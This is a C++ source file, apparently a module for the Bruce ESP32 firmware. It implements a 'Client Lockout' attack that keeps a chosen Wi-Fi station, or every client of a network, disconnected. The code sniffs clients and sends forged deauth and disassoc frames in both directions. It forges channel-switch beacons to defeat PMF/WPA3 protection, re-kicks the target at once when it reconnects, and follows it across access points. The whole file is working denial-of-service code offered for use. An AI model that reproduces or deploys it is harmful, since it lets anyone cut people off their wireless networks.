// ============================================================================
//  deauth_lock.cpp - "Client Lockout" persistent kick module for Bruce
//
//  Keeps a chosen station off its AP for as long as the screen is open.
//  Shows the SSID being defended against, the target's vendor, and a live
//  downtime counter. Follows the client if it roams to another BSSID of the
//  same network.
//
//  Stability pass: throttled instant burst, portMUX-protected shared state,
//  watchdog feeding in the sniffer, debounced re-arm.
//
//  Nothing in the stock wifi_atks / deauther path is modified; this file
//  only uses their public helpers.
// ============================================================================

#include "deauth_lock.h"

#include "core/display.h"
#include "core/net_utils.h"
#include "core/utils.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h"
#include "deauther.h"
#include "scan_hosts.h"
#include "wifi_atks.h"

#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <globals.h>
#include <stdio.h>
#include <string.h>

// ---- provided by wifi_atks.cpp / deauther.cpp -----------------------------
extern bool showHiddenNetworks;
extern String getVendorFromMAC(const String &mac);
bool wifi_atk_setWifi();
bool wifi_atk_unsetWifi();

// ---- tuning --------------------------------------------------------------
#define LOCK_MAX_BSSID       8      // max APs of the same SSID we chase
#define LOCK_MAX_CLIENTS     24     // max stations remembered per scan
#define LOCK_SCAN_MS         9000   // client discovery window
#define LOCK_CHANNEL_RELOCK  20     // ms between forced channel writes
#define LOCK_BURST_REPEAT    6      // repeats per frame variant per cycle
#define LOCK_BCAST_EVERY     4      // cycle interval for the broadcast frame
#define LOCK_CSA_FALLBACK    1      // 1 = add CSA frame (helps vs PMF/WPA3)
#define LOCK_BACKOFF_MS      1000   // silence before the client counts as "down"

// ---- stability -----------------------------------------------------------
#define LOCK_INSTANT_BURST   8      // burst blocks fired on a reconnect
#define LOCK_INSTANT_GAP_MS  5      // pause between instant burst blocks
#define LOCK_KICK_ARM_MS     120    // debounce before the instant kick re-arms
#define LOCK_WDT_YIELD_EVERY 32     // packets between taskYIELD() calls
#define LOCK_WDT_NAP_EVERY   128    // packets between 1-tick naps
#define LOCK_LOOP_TAIL_MS    10     // tail delay of the main loop

// ---- layout --------------------------------------------------------------
#define LOCK_ROW_ID     32
#define LOCK_ROW_SSID   41
#define LOCK_ROW_NET    50
#define LOCK_ROW_KICKS  59
#define LOCK_ROW_DOWN   68
#define LOCK_ROW_REJOIN 77
#define LOCK_ROW_HINT   90
#define LOCK_TEXT_W     (tftWidth - 2 * BORDER_PAD_X)

// ---- state ---------------------------------------------------------------
struct LockAp {
    uint8_t bssid[6];
    uint8_t channel;
};

static LockAp  lockAps[LOCK_MAX_BSSID];
static uint8_t lockApCount = 0;

struct LockSta {
    uint8_t mac[6];
    int8_t  rssi;
};
static LockSta  lockStas[LOCK_MAX_CLIENTS];
static volatile uint8_t lockStaCount = 0;
static volatile bool    lockScanning = false;

static uint8_t lockTarget[6];
static bool    lockKickAll = false;
static uint32_t lockKicks = 0;
static uint32_t lockRate  = 0;

// live identity / downtime tracking - all fixed buffers, no heap in the loop
static char     lockSsid[33]     = {0};
static char     lockVendor[24]   = {0};
static char     lockMacBuf[18]   = {0};
static char     lockIdLine[64]   = {0};

// shared with the sniffer - always touched inside lockMux
static portMUX_TYPE     lockMux       = portMUX_INITIALIZER_UNLOCKED;
static volatile uint32_t lockLastHeard = 0;
static volatile uint32_t lockRejoins   = 0;
static volatile bool     lockWasUp     = false;
static volatile bool     lockKickNow   = false;
static volatile uint32_t lockLastKick  = 0;

// ---- small helpers -------------------------------------------------------
static inline bool macEq(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 6) == 0;
}

static bool isLockBssid(const uint8_t *mac) {
    for (uint8_t i = 0; i < lockApCount; i++) {
        if (macEq(lockAps[i].bssid, mac)) return true;
    }
    return false;
}

static bool isMulticast(const uint8_t *mac) { return (mac[0] & 0x01) != 0; }

static void lockResetUi() {
    options.clear();
    options.shrink_to_fit();
    SelPress = false;
    EscPress = false;
    PrevPress = false;
    NextPress = false;
    returnToMenu = false;
    tft.fillScreen(bruceConfig.bgColor);
}

static String lockMacStr(const uint8_t *mac) { return macToString(mac); }

static void macToChars(const uint8_t *mac, char *out) {
    snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

static const uint8_t *lockBssidForChannel(uint8_t ch) {
    for (uint8_t i = 0; i < lockApCount; i++) {
        if (lockAps[i].channel == ch) return lockAps[i].bssid;
    }
    return lockApCount ? lockAps[0].bssid : lockTarget;
}

// ---- client discovery / presence ----------------------------------------
static void lockAddSta(const uint8_t *mac, int8_t rssi) {
    for (uint8_t i = 0; i < lockStaCount; i++) {
        if (macEq(lockStas[i].mac, mac)) {
            if (rssi > lockStas[i].rssi) lockStas[i].rssi = rssi;
            return;
        }
    }
    if (lockStaCount >= LOCK_MAX_CLIENTS) return;
    memcpy(lockStas[lockStaCount].mac, mac, 6);
    lockStas[lockStaCount].rssi = rssi;
    lockStaCount++;
}

// Runs in the WiFi task: allocation-free, short, and watchdog friendly.
static void lockSnifferCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    static uint32_t pktCount = 0;

    if (!lockScanning) return;
    if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;

    // feed the watchdog - the sniffer can be called thousands of times a second
    pktCount++;
    if ((pktCount & (LOCK_WDT_YIELD_EVERY - 1)) == 0) taskYIELD();
    if ((pktCount & (LOCK_WDT_NAP_EVERY - 1)) == 0) vTaskDelay(1 / portTICK_PERIOD_MS);

    auto *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *hdr = pkt->payload;
    const uint8_t *a1 = hdr + 4;   // RA / DA
    const uint8_t *a2 = hdr + 10;  // TA / SA
    const uint8_t *a3 = hdr + 16;  // BSSID

    const uint8_t *cand = nullptr;
    if (isLockBssid(a2)) {
        cand = a1;
    } else if (isLockBssid(a1)) {
        cand = a2;
    } else if (isLockBssid(a3)) {
        cand = a2;
    }
    if (!cand) return;
    if (isLockBssid(cand) || isMulticast(cand)) return;

    lockAddSta(cand, (int8_t)pkt->rx_ctrl.rssi);

    // Presence tracking. Our own injected deauth (0xC0) / disassoc (0xA0)
    // frames carry the target as transmitter too, so skip those or the timer
    // would never advance and the instant kick would loop on itself.
    bool isTarget = lockKickAll ? true : macEq(cand, lockTarget);
    if (!isTarget) return;

    uint8_t subtype = (hdr[0] >> 4) & 0x0F;
    bool injected = (type == WIFI_PKT_MGMT) && (subtype == 0x0A || subtype == 0x0C);
    if (injected) return;

    portENTER_CRITICAL(&lockMux);
    lockLastHeard = millis();   // timer snaps back to 0s immediately
    if (!lockWasUp) {
        lockWasUp = true;
        lockRejoins++;
        // debounce: a reconnect storm must not re-arm on every single frame
        if (millis() - lockLastKick > LOCK_KICK_ARM_MS) lockKickNow = true;
    }
    portEXIT_CRITICAL(&lockMux);
}

// ---- frame construction --------------------------------------------------
//  0xA0 disassoc, 0xC0 deauth; 3-address header + reason code.
static void lockBuildFrame(
    uint8_t *f, const uint8_t *dest, const uint8_t *src, const uint8_t *bssid, uint8_t reason,
    bool disassoc
) {
    f[0] = disassoc ? 0xA0 : 0xC0;
    f[1] = 0x00;
    f[2] = 0x00;  // duration
    f[3] = 0x00;
    memcpy(&f[4], dest, 6);
    memcpy(&f[10], src, 6);
    memcpy(&f[16], bssid, 6);
    uint16_t seq = (uint16_t)random(0, 4096);
    f[22] = (uint8_t)((seq >> 4) & 0xFF);
    f[23] = (uint8_t)((seq & 0x0F) << 4);
    f[24] = reason;
    f[25] = 0x00;
}

// CSA (channel switch announcement) beacon body: 0x25 0x03 ch 0x03
// Makes the client believe the AP moves channel, so it drops the link even
// when PMF protects the deauth itself.
static void lockBuildCsa(
    uint8_t *f, const uint8_t *bssid, const uint8_t *ssid, uint8_t ssidLen, uint8_t fromCh, uint8_t toCh
) {
    if (ssidLen > 32) ssidLen = 32;
    memset(f, 0, 128);
    f[0] = 0x80;
    f[1] = 0x00;
    memset(&f[4], 0xFF, 6);
    memcpy(&f[10], bssid, 6);
    memcpy(&f[16], bssid, 6);
    f[32] = 0x64;  // beacon interval 100
    f[33] = 0x00;
    f[34] = 0x11;  // capability: ESS
    f[35] = 0x04;
    f[36] = 0x00;  // SSID tag
    f[37] = ssidLen;
    if (ssidLen) memcpy(&f[38], ssid, ssidLen);
    uint8_t *p = &f[38 + ssidLen];
    *p++ = 0x01; *p++ = 0x04; *p++ = 0x82; *p++ = 0x84; *p++ = 0x8B; *p++ = 0x96;
    *p++ = 0x03; *p++ = 0x01; *p++ = fromCh;
    *p++ = 0x25; *p++ = 0x03; *p++ = toCh; *p++ = 0x03;  // CSA: new ch, count 3
}

static inline void lockTx(const uint8_t *f, int len) {
    wifiRawTx(WIFI_IF_AP, f, len);
    vTaskDelay(1 / portTICK_PERIOD_MS);
}

// One deauth+disassoc pair in both directions
static void lockFireQuad(const uint8_t *bssid, uint8_t reason, int repeat) {
    uint8_t fA2S[26], fDisA2S[26], fS2A[26], fDisS2A[26];
    for (int r = 0; r < repeat; r++) {
        lockBuildFrame(fA2S,    lockTarget, bssid, bssid, reason, false);
        lockBuildFrame(fDisA2S, lockTarget, bssid, bssid, reason, true);
        lockBuildFrame(fS2A,    bssid, lockTarget, bssid, reason, false);
        lockBuildFrame(fDisS2A, bssid, lockTarget, bssid, reason, true);
        lockTx(fA2S, 26);
        lockTx(fDisA2S, 26);
        lockTx(fS2A, 26);
        lockTx(fDisS2A, 26);
        lockKicks += 4;
    }
}

// ---- direct-draw text helpers (no String, no padprintln) -----------------
static void lockRow(int y, const char *txt, uint16_t color) {
    tft.fillRect(BORDER_PAD_X - 1, y, LOCK_TEXT_W + 2, LH * FP, bruceConfig.bgColor);
    tft.setTextColor(color, bruceConfig.bgColor);
    tft.setTextSize(FP);
    tft.setCursor(BORDER_PAD_X, y);
    tft.print(txt);
}

// ---- the attack loop -----------------------------------------------------
static void lockRun(const String &ssid) {
    static const uint8_t REASONS[] = {0x01, 0x02, 0x04, 0x05, 0x06, 0x07, 0x08};

    uint8_t fBcast[26];
    uint8_t fCsa[128];
    int lastCh = -1;
    uint32_t lastRelock = 0, lastRedraw = 0, cycle = 0;
    uint32_t rateWindow = millis(), rateKicks = 0;
    char line[48];

    // ---- build identity once, no heap afterwards ----
    strncpy(lockSsid, ssid.c_str(), sizeof(lockSsid) - 1);
    lockSsid[sizeof(lockSsid) - 1] = '\0';

    if (lockKickAll) {
        snprintf(lockIdLine, sizeof(lockIdLine), "Target: ALL CLIENTS - %s", lockSsid);
    } else {
        macToChars(lockTarget, lockMacBuf);
        String v = getVendorFromMAC(lockMacStr(lockTarget));
        strncpy(lockVendor, v.c_str(), sizeof(lockVendor) - 1);
        lockVendor[sizeof(lockVendor) - 1] = '\0';
        if (lockVendor[0] == '\0' || strcmp(lockVendor, "Unknown") == 0) {
            snprintf(lockIdLine, sizeof(lockIdLine), "Target: %s", lockMacBuf);
        } else {
            snprintf(lockIdLine, sizeof(lockIdLine), "Target: %s - %s", lockVendor, lockMacBuf);
        }
    }

    lockLastHeard = millis();
    lockLastKick = 0;
    lockRejoins = 0;
    lockWasUp = true;
    lockKickNow = false;

    lockScanning = true;
    esp_wifi_set_promiscuous_rx_cb(lockSnifferCb);
    wifi_promiscuous_filter_t filter = {.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL};
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous(true);

    drawMainBorderWithTitle("Client Lockout");
    tft.setTextSize(FP);
    lockRow(LOCK_ROW_ID, lockIdLine, bruceConfig.priColor);
    if (!lockKickAll) {
        snprintf(line, sizeof(line), "SSID: %s", lockSsid);
        lockRow(LOCK_ROW_SSID, line, bruceConfig.priColor);
    }
    lockRow(LOCK_ROW_HINT, "OK = burst   Esc = stop", bruceConfig.priColor);

    while (true) {
        // ---- instant re-kick: target was heard again ----
        bool kick = false;
        portENTER_CRITICAL(&lockMux);
        if (lockKickNow) {
            lockKickNow = false;
            kick = true;
        }
        portEXIT_CRITICAL(&lockMux);

        if (kick) {
            uint8_t ch = (lastCh > 0) ? (uint8_t)lastCh
                                      : (lockApCount ? lockAps[0].channel : 1);
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            lastCh = ch;
            lastRelock = millis();
            const uint8_t *bssid = lockBssidForChannel(ch);

            // paced burst - the Wi-Fi stack gets a breather between blocks
            for (int b = 0; b < LOCK_INSTANT_BURST; b++) {
                lockFireQuad(bssid, REASONS[random(sizeof(REASONS))], 1);
                rateKicks += 4;
                vTaskDelay(LOCK_INSTANT_GAP_MS / portTICK_PERIOD_MS);
            }

            portENTER_CRITICAL(&lockMux);
            lockLastKick = millis();
            portEXIT_CRITICAL(&lockMux);
        }

        for (uint8_t ai = 0; ai < lockApCount && !EscPress; ai++) {
            const uint8_t *bssid = lockAps[ai].bssid;
            uint8_t ch = lockAps[ai].channel;

            // hard channel lock, re-asserted on a short interval and on any hop
            if (ch != lastCh || millis() - lastRelock > LOCK_CHANNEL_RELOCK) {
                esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
                lastCh = ch;
                lastRelock = millis();
                vTaskDelay(20 / portTICK_PERIOD_MS);
            }

            uint8_t reason = REASONS[random(sizeof(REASONS))];
            lockFireQuad(bssid, reason, LOCK_BURST_REPEAT);
            rateKicks += 4 * LOCK_BURST_REPEAT;

#if LOCK_CSA_FALLBACK
            // every other cycle, also nudge the client off with a CSA
            if (cycle & 1) {
                uint8_t toCh = (ch < 13) ? ch + 1 : 1;
                lockBuildCsa(fCsa, bssid, (const uint8_t *)lockSsid, strlen(lockSsid), ch, toCh);
                int len = 38 + (strlen(lockSsid) > 32 ? 32 : strlen(lockSsid)) + 14;
                lockTx(fCsa, len);
                lockKicks++;
                rateKicks++;
            }
#endif

            if (cycle % LOCK_BCAST_EVERY == 0) {
                lockBuildFrame(fBcast, (const uint8_t *)"\xFF\xFF\xFF\xFF\xFF\xFF", bssid, bssid,
                               reason, false);
                lockTx(fBcast, 26);
                lockKicks++;
                rateKicks++;
            }
        }
        cycle++;

        if (millis() - rateWindow >= 1000) {
            lockRate = rateKicks;
            rateKicks = 0;
            rateWindow = millis();
        }

        // absence detection only after the backoff window
        if (millis() - lockLastHeard > LOCK_BACKOFF_MS) lockWasUp = false;

        if (millis() - lastRedraw >= 400) {
            lastRedraw = millis();

            uint32_t silence = millis() - lockLastHeard;
            bool isDown = silence > LOCK_BACKOFF_MS;

            snprintf(line, sizeof(line), "APs:%u  CH:%d  %lu/s",
                     (unsigned)lockApCount, lastCh, (unsigned long)lockRate);
            lockRow(LOCK_ROW_NET, line, bruceConfig.priColor);

            snprintf(line, sizeof(line), "Kicks: %lu", (unsigned long)lockKicks);
            lockRow(LOCK_ROW_KICKS, line, bruceConfig.priColor);

            snprintf(line, sizeof(line), "Down for: %lus", (unsigned long)(silence / 1000));
            lockRow(LOCK_ROW_DOWN, line, isDown ? TFT_GREEN : TFT_YELLOW);

            snprintf(line, sizeof(line), "Rejoins: %lu", (unsigned long)lockRejoins);
            lockRow(LOCK_ROW_REJOIN, line, bruceConfig.priColor);
        }

        if (check(SelPress)) {
            uint8_t ch = lastCh > 0 ? (uint8_t)lastCh : 1;
            const uint8_t *bssid = lockBssidForChannel(ch);
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            lockFireQuad(bssid, 0x07, 20);
        }

        if (check(EscPress)) break;

        // healthy tail delay: lets TX drain and keeps the idle task fed
        vTaskDelay(LOCK_LOOP_TAIL_MS / portTICK_PERIOD_MS);
    }

    lockScanning = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);

    tft.fillRect(0, tftHeight - 50, tftWidth, 50, TFT_BLACK);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    snprintf(line, sizeof(line), "Stopped. Kicks: %lu", (unsigned long)lockKicks);
    tft.setCursor(BORDER_PAD_X, tftHeight - 40);
    tft.print(line);
    snprintf(line, sizeof(line), "Downtime: %lus", (unsigned long)((millis() - lockLastHeard) / 1000));
    tft.setCursor(BORDER_PAD_X, tftHeight - 28);
    tft.print(line);
    delay(900);
    returnToMenu = true;
}

// ---- selection screens ---------------------------------------------------
static uint8_t lockScanClients(uint8_t channel) {
    lockStaCount = 0;
    lockScanning = true;

    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    esp_wifi_set_promiscuous_rx_cb(lockSnifferCb);
    wifi_promiscuous_filter_t filter = {.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL};
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous(true);

    uint32_t start = millis();
    drawMainBorderWithTitle("Scanning Clients");
    tft.setTextSize(FP);
    padprintln("SSID AP channel: " + String(channel));
    padprintln("Listening " + String(LOCK_SCAN_MS / 1000) + "s...");

    while (millis() - start < LOCK_SCAN_MS) {
        tft.fillRect(0, 78, tftWidth, 30, bruceConfig.bgColor);
        tft.setCursor(BORDER_PAD_X, 78);
        padprintln("Clients: " + String(lockStaCount));
        if (check(EscPress)) break;
        vTaskDelay(200 / portTICK_PERIOD_MS);
    }

    lockScanning = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    EscPress = false;
    return lockStaCount;
}

static void lockClientPicker(const String &ssid) {
    uint8_t channel = 0;
    for (uint8_t i = 0; i < lockApCount; i++) {
        if (lockAps[i].channel) {
            channel = lockAps[i].channel;
            break;
        }
    }

    while (true) {
        uint8_t found = lockScanClients(channel);

        options.clear();
        for (uint8_t i = 0; i < found; i++) {
            String mac = lockMacStr(lockStas[i].mac);
            String vendor = getVendorFromMAC(mac);
            String label = (vendor != "Unknown" ? vendor + " " : "") + mac + " " +
                           String(lockStas[i].rssi) + "dBm";
            uint8_t idx = i;
            options.push_back({label.c_str(), [=]() {
                                   memcpy(lockTarget, lockStas[idx].mac, 6);
                                   lockKickAll = false;
                                   lockRun(ssid);
                               }});
        }
        options.push_back({"Kick ALL clients", [=]() {
                               memset(lockTarget, 0xFF, 6);
                               lockKickAll = true;
                               lockRun(ssid);
                           }});
        options.push_back({"Rescan", [=]() { returnToMenu = false; }});
        options.push_back({"Back", [=]() { returnToMenu = true; }});
        addOptionToMainMenu();

        loopOptions(options);
        if (!returnToMenu) continue;
        break;
    }
}

// ---- entry point ---------------------------------------------------------
void deauthLockMenu() {
    cleanlyStopWebUiForWiFiFeature();
    lockResetUi();

    if (!wifi_atk_setWifi()) return;

    lockApCount = 0;
    lockStaCount = 0;

    displayTextLine("Scanning..");
    int nets = WiFi.scanNetworks(false, showHiddenNetworks);

    struct Scanned {
        String ssid;
        String bssid;
        uint8_t channel;
        int32_t rssi;
    };
    std::vector<Scanned> hits;
    for (int i = 0; i < nets; i++) {
        if (WiFi.SSID(i).length() == 0) continue;
        hits.push_back({WiFi.SSID(i), WiFi.BSSIDstr(i), (uint8_t)WiFi.channel(i), WiFi.RSSI(i)});
    }

    if (hits.empty()) {
        displayError("No networks found", true);
        wifi_atk_unsetWifi();
        returnToMenu = true;
        return;
    }

    while (true) {
        lockResetUi();
        options.clear();
        for (size_t i = 0; i < hits.size(); i++) {
            String label = hits[i].ssid + " (" + String(hits[i].rssi) + "dBm|ch" +
                           String(hits[i].channel) + ")";
            size_t idx = i;
            options.push_back({label.c_str(), [=]() {
                                   // collect every BSSID of the same SSID
                                   lockApCount = 0;
                                   for (size_t k = 0; k < hits.size() &&
                                                     lockApCount < LOCK_MAX_BSSID; k++) {
                                       if (hits[k].ssid != hits[idx].ssid) continue;
                                       uint8_t mac[6];
                                       sscanf(hits[k].bssid.c_str(),
                                              "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
                                              &mac[0], &mac[1], &mac[2], &mac[3],
                                              &mac[4], &mac[5]);
                                       memcpy(lockAps[lockApCount].bssid, mac, 6);
                                       lockAps[lockApCount].channel = hits[k].channel;
                                       lockApCount++;
                                   }
                                   lockClientPicker(hits[idx].ssid);
                               }});
        }
        options.push_back({"Back", [=]() { returnToMenu = true; }});
        addOptionToMainMenu();

        loopOptions(options);
        if (returnToMenu) break;
    }

    wifi_atk_unsetWifi();
    returnToMenu = true;
}
